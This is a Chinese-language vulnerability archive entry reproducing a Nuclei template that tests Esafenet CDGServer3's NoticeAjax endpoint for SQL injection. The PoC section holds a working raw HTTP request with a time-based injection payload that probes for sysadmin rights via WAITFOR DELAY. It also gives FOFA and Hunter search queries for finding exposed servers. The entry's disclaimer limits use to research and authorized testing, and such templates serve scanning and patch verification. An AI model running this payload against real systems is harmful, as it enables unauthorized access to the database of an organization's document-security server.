---
title: 'esafenet-noticeajax-sqli: Esafenet CDG NoticeAjax - Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: esafenet
product: esafenet-noticeajax
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-noticeajax-sqli.yaml
biupoc_url: https://poc.biu.life/ti/fLmB4X0po9aj35qXW9gUKsJiKHF-7AUskcYGFgMUM_cLzPzx2J3xCyo5pv8seNg08wLf7_0-cnB39ZNPv5wVLpJclW3dFp3NtLlnpoIxtw
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-noticeajax-sqli.yaml
- https://s4e.io/tools/esafenet-cdgserver3-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-noticeajax-sqli.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_568.html
- https://isc.sans.edu/diary/32364
---

# esafenet-noticeajax-sqli: Esafenet CDG NoticeAjax - Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fLmB4X0po9aj35qXW9gUKsJiKHF-7AUskcYGFgMUM_cLzPzx2J3xCyo5pv8seNg08wLf7_0-cnB39ZNPv5wVLpJclW3dFp3NtLlnpoIxtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：esafenet-noticeajax
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CDGServer3 NoticeAjax Interface Sql Injection.

## PoC

```yaml
id: esafenet-noticeajax-sqli

info:
  name: Esafenet CDG NoticeAjax - Sql Injection
  author: adeljck
  severity: high
  description: |
    CDGServer3 NoticeAjax Interface Sql Injection.
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="电子文档安全管理系统",body="CDGServer3/"
    hunter-query: web.title="电子文档安全管理系统",web.body="CDGServer3/"
    product: electronic_document_security_management_system
    vendor: esafenet
  tags: esafenet,sqli,vuln

http:
  - raw:
      - |
        @timeout: 10s
        POST /CDGServer3/NoticeAjax;Service HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
        Content-Type: application/x-www-form-urlencoded

        command=delNotice&noticeId=123';if+(select+IS_SRVROLEMEMBER('sysadmin'))=1+WAITFOR+DELAY+'0:0:5'--

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type,"text/xml")'
          - 'contains(body,"OK")'
          - 'status_code == 200'
        condition: and
# digest: 490a0046304402202d10376d3eb84c94492433f6d07761814ce59a95171ce0c4dab10c4745afd46202201a64e5dd53a07d27bcbfa88cc3c776a3c9ddb87a5c4c2b90f770fac5d2c15fe4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_esafenet-noticeajax-sqli-esafenet-cdg-noticeajax-sql-injection.yaml`](../../pocs/2025/2025_esafenet-noticeajax-sqli-esafenet-cdg-noticeajax-sql-injection.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-noticeajax-sqli.yaml
- https://s4e.io/tools/esafenet-cdgserver3-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-noticeajax-sqli.yaml
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_568.html
- https://isc.sans.edu/diary/32364
